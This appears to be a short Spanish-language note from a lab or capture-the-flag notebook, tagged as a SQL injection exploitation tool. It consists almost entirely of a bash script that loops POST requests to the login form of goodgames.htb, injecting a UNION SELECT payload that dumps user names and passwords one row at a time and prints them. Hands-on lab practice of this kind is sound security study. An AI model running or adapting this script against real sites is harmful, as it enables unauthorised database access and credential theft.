
---
- Tags: #herramienta #script #SQLi #explotación #bash #python
- ---

**SCRIPT BASH BÁSICO MEDIANTE PETICIONES POST**

```bash
#!/usr/bin/bash

#CTRL + C

function ctrl_c(){
    echo -e "\n\n[!] Saliendo...\n\n"
    exit 1;

}

trap ctrl_c SIGINT

#funcion

for i in $(seq 0 100); do
    server_data="$(curl -s -X POST 'http://goodgames.htb/login' --data "email=test@test.com' union select 1,2,3,group_concat(name,0x3a,password)from user limit ${i},1-- -&password=etst")"
    server_data_output="$(echo "$server_data" | grep "Welcome" | sed 's/^  *//' | awk 'NF{print $NF}' | awk '{print $1}' FS="<")"
    echo -e "\n[+] Información en posición $i pertenece a  [ $server_data_output ]"
done

```

